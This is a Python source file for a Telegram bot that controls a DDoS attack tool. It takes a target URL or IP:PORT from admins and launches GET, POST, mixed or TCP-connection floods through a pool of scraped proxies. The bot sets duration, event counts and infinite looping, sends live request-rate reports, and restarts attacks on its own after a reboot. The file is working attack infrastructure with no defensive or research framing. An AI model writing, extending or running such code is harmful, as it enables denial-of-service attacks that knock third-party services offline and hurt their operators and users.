import asyncio
import logging
import os
import time

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes

from .config import ADMIN_IDS, BOT_TOKEN, STOCK_PATH, STATE_PATH
from .crypto_store import load, save
from . import attacker, profiler

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger("bot")

_state = {
    "attack_running": False,
    "attack_task": None,
    "stop_event": None,
    "stats": None,
    "pool": None,
    "config": None,
    "live_task": None,
    "user_flow": {},  # uid -> {"step": str, "target": str, ...}
}

def is_admin(uid):
    return uid in ADMIN_IDS

def _main_menu():
    kb = [
        [InlineKeyboardButton("📊 Dashboard", callback_data="dash"),
         InlineKeyboardButton("🔎 Proxy Stats", callback_data="proxies")],
        [InlineKeyboardButton("⚔️ Attack", callback_data="attack"),
         InlineKeyboardButton("🛑 Stop", callback_data="stop")],
        [InlineKeyboardButton("🔄 Run Scrape", callback_data="scrape"),
         InlineKeyboardButton("📈 Status", callback_data="status")],
    ]
    return InlineKeyboardMarkup(kb)

def _back():
    return InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Back", callback_data="menu")]])

async def _require_admin(update, ctx):
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.effective_message.reply_text("⛔ Unauthorized.")
        return False
    return True

async def cmd_start(update, ctx):
    if not await _require_admin(update, ctx): return
    await update.message.reply_text("👋 chop online.", reply_markup=_main_menu())

async def cmd_menu(update, ctx):
    if not await _require_admin(update, ctx): return
    await update.message.reply_text("Control panel:", reply_markup=_main_menu())

async def cmd_admins(update, ctx):
    if not await _require_admin(update, ctx): return
    await update.message.reply_text("Admins: " + ", ".join(str(x) for x in ADMIN_IDS))

async def cmd_stop(update, ctx):
    if not await _require_admin(update, ctx): return
    if _state["stop_event"]:
        _state["stop_event"].set()
    await update.message.reply_text("🛑 stopping attack...")

async def cmd_status(update, ctx):
    if not await _require_admin(update, ctx): return
    await update.message.reply_text(_format_status())

async def cmd_proxies(update, ctx):
    if not await _require_admin(update, ctx): return
    stock = load(STOCK_PATH) or {"proxies": [], "counts": {}}
    await update.message.reply_text(_format_proxies(stock))

async def cmd_scrape(update, ctx):
    if not await _require_admin(update, ctx): return
    await update.message.reply_text("🔄 running scrape (in-process, may take a while)...")
    loop = asyncio.get_event_loop()
    try:
        await loop.run_in_executor(None, profiler.run)
        await update.message.reply_text("✅ scrape done.")
    except Exception as e:
        await update.message.reply_text(f"❌ scrape failed: {e}")

async def cmd_attack(update, ctx):
    if not await _require_admin(update, ctx): return
    uid = update.effective_user.id
    _state["user_flow"][uid] = {"step": "target"}
    await update.message.reply_text("🎯 Send target (URL or IP:PORT):")

async def on_text(update, ctx):
    if not await _require_admin(update, ctx): return
    uid = update.effective_user.id
    flow = _state["user_flow"].get(uid)
    if not flow:
        return
    text = update.message.text.strip()
    step = flow["step"]
    if step == "target":
        flow["target"] = text
        flow["step"] = "mode"
        kb = [
            [InlineKeyboardButton("GET flood", callback_data="m:get"),
             InlineKeyboardButton("POST flood", callback_data="m:post")],
            [InlineKeyboardButton("Mixed", callback_data="m:mixed"),
             InlineKeyboardButton("TCP conn (L4)", callback_data="m:tcpconn")],
        ]
        await update.message.reply_text("Select mode:", reply_markup=InlineKeyboardMarkup(kb))
    elif step == "duration":
        try:
            flow["duration"] = int(text)
            flow["step"] = "total"
            await update.message.reply_text("Total events per round? (100-1000000)")
        except ValueError:
            await update.message.reply_text("❌ number please.")
    elif step == "total":
        try:
            flow["total"] = int(text)
            flow["step"] = "loops"
            await update.message.reply_text("Infinite loop? reply yes / no")
        except ValueError:
            await update.message.reply_text("❌ number please.")
    elif step == "loops":
        infinite = text.lower() in ("yes", "y")
        flow["infinite"] = infinite
        _state["user_flow"].pop(uid, None)
        await _start_attack(update, ctx, flow)

async def on_cb(update, ctx):
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.edit_message_text("⛔ Unauthorized."); return
    data = q.data
    if data == "menu":
        await q.edit_message_text("Control panel:", reply_markup=_main_menu())
    elif data == "dash":
        await q.edit_message_text(_format_status(), reply_markup=_back())
    elif data == "proxies":
        stock = load(STOCK_PATH) or {"proxies": [], "counts": {}}
        await q.edit_message_text(_format_proxies(stock), reply_markup=_back())
    elif data == "status":
        await q.edit_message_text(_format_status(), reply_markup=_back())
    elif data == "stop":
        if _state["stop_event"]:
            _state["stop_event"].set()
        await q.edit_message_text("🛑 stopping.", reply_markup=_back())
    elif data == "scrape":
        await q.edit_message_text("🔄 running scrape...")
        loop = asyncio.get_event_loop()
        try:
            await loop.run_in_executor(None, profiler.run)
            await q.edit_message_text("✅ scrape done.", reply_markup=_back())
        except Exception as e:
            await q.edit_message_text(f"❌ {e}", reply_markup=_back())
    elif data == "attack":
        uid = q.from_user.id
        _state["user_flow"][uid] = {"step": "target"}
        await q.edit_message_text("🎯 Send target (URL or IP:PORT):")
    elif data.startswith("m:"):
        uid = q.from_user.id
        flow = _state["user_flow"].get(uid, {})
        flow["mode"] = data.split(":", 1)[1]
        flow["step"] = "duration"
        _state["user_flow"][uid] = flow
        await q.edit_message_text(f"Mode = {flow['mode']}\nDuration seconds (10-3600)?")

async def _start_attack(update, ctx, cfg):
    if _state["attack_running"]:
        await update.effective_message.reply_text("⚠️ attack already running. /stop first.")
        return
    stock = load(STOCK_PATH) or {"proxies": []}
    urls = []
    for p in stock.get("proxies", []):
        if p.get("result") in ("GOOD", "LIMITED"):
            urls.append(f"{p['protocol'].lower()}://{p['proxy']}")
    if not urls:
        await update.effective_message.reply_text("❌ no healthy proxies in stock. run /scrape first.")
        return
    pool = attacker.Pool(urls)
    stats = attacker.Stats()
    stop_event = asyncio.Event()
    _state.update({
        "attack_running": True,
        "attack_task": None,
        "stop_event": stop_event,
        "stats": stats,
        "pool": pool,
        "config": cfg,
    })
    save(STATE_PATH, {"attack_running": True, "config": cfg})
    await update.effective_message.reply_text(
        f"🚀 attacking {cfg['target']} | mode={cfg['mode']} | dur={cfg['duration']}s | total={cfg['total']} | infinite={cfg['infinite']}"
    )
    task = asyncio.create_task(_attack_supervisor(ctx, cfg, pool, stats, stop_event))
    _state["attack_task"] = task
    live = asyncio.create_task(_live_status(ctx, stats, pool, stop_event))
    _state["live_task"] = live

async def _attack_supervisor(ctx, cfg, pool, stats, stop_event):
    try:
        while not stop_event.is_set():
            stats.rounds += 1
            pool.reset_health()
            await ctx.bot.send_message(chat_id=list(ADMIN_IDS)[0], text=f"🔁 round {stats.rounds} started")
            await attacker.attack_loop(cfg["target"], cfg["mode"], cfg["duration"], cfg["total"], pool, stats, stop_event)
            if not cfg.get("infinite", False):
                break
            if stop_event.is_set():
                break
            await asyncio.sleep(2)
    except Exception as e:
        log.exception("attack")
        await ctx.bot.send_message(chat_id=list(ADMIN_IDS)[0], text=f"❌ attack crashed: {e}")
    finally:
        _state["attack_running"] = False
        save(STATE_PATH, {"attack_running": False})
        await ctx.bot.send_message(chat_id=list(ADMIN_IDS)[0], text="🏁 attack finished.")

async def _live_status(ctx, stats, pool, stop_event):
    while not stop_event.is_set() and _state["attack_running"]:
        await asyncio.sleep(30)
        try:
            await ctx.bot.send_message(chat_id=list(ADMIN_IDS)[0], text=_format_status())
        except Exception:
            pass

def _format_status():
    if not _state["attack_running"]:
        return "🟢 idle. no attack running."
    s = _state["stats"]; p = _state["pool"]; c = _state["config"]
    elapsed = time.time() - s.start
    rps = s.sent / max(elapsed, 1)
    return (
        f"🔴 ATTACK LIVE\n"
        f"target: {c['target']}\n"
        f"mode: {c['mode']} | loop: {s.rounds} | infinite: {c.get('infinite')}\n"
        f"elapsed: {elapsed:.0f}s\n"
        f"sent: {s.sent} | ok: {s.ok} | 4xx: {s.s4xx} | 5xx: {s.s5xx} | err: {s.err} | to: {s.timeout}\n"
        f"l4: {s.l4_sent} (err {s.l4_err})\n"
        f"rps: {rps:.1f} | proxies: {p.alive()}/{p.total()} alive"
    )

def _format_proxies(stock):
    cs = stock.get("counts", {})
    by_proto = {}
    by_result = {"GOOD": 0, "LIMITED": 0, "DEAD": 0}
    lat_sum = 0.0; lat_n = 0
    for p in stock.get("proxies", []):
        by_proto[p["protocol"]] = by_proto.get(p["protocol"], 0) + 1
        by_result[p["result"]] = by_result.get(p["result"], 0) + 1
        if p.get("latency"):
            lat_sum += p["latency"]; lat_n += 1
    avg_lat = (lat_sum / lat_n) if lat_n else 0
    lines = [
        "📦 PROXY STOCK",
        f"total: {cs.get('total', 0)}",
        f"GOOD: {by_result.get('GOOD', 0)} | LIMITED: {by_result.get('LIMITED', 0)} | DEAD: {by_result.get('DEAD', 0)}",
        f"avg latency: {avg_lat:.2f}s",
        "protocols:",
    ]
    for k, v in by_proto.items():
        lines.append(f"  {k}: {v}")
    return "\n".join(lines)

async def on_startup(app):
    # auto-resume attack if state said running
    st = load(STATE_PATH) or {}
    if st.get("attack_running"):
        cfg = st.get("config") or {}
        if cfg.get("target"):
            log.info("resuming attack from persisted state")
            asyncio.create_task(_resume_attack(app, cfg))

async def _resume_attack(app, cfg):
    class _Ctx:
        bot = app.bot
        user_data = {}
        chat_data = {}
        bot_data = {}
        class _msg:
            @staticmethod
            async def reply_text(*a, **k):
                pass
        effective_message = _msg()
    ctx = _Ctx()
    stock = load(STOCK_PATH) or {"proxies": []}
    urls = [f"{p['protocol'].lower()}://{p['proxy']}" for p in stock.get("proxies", []) if p.get("result") in ("GOOD", "LIMITED")]
    if not urls:
        return
    pool = attacker.Pool(urls)
    stats = attacker.Stats()
    stop_event = asyncio.Event()
    _state.update({
        "attack_running": True,
        "stop_event": stop_event,
        "stats": stats,
        "pool": pool,
        "config": cfg,
    })
    asyncio.create_task(_attack_supervisor(ctx, cfg, pool, stats, stop_event))
    asyncio.create_task(_live_status(ctx, stats, pool, stop_event))

def build_app():
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN missing")
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("menu", cmd_menu))
    app.add_handler(CommandHandler("admins", cmd_admins))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(CommandHandler("proxies", cmd_proxies))
    app.add_handler(CommandHandler("scrape", cmd_scrape))
    app.add_handler(CommandHandler("attack", cmd_attack))
    app.add_handler(CallbackQueryHandler(on_cb))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.post_init = on_startup
    return app

def main():
    app = build_app()
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
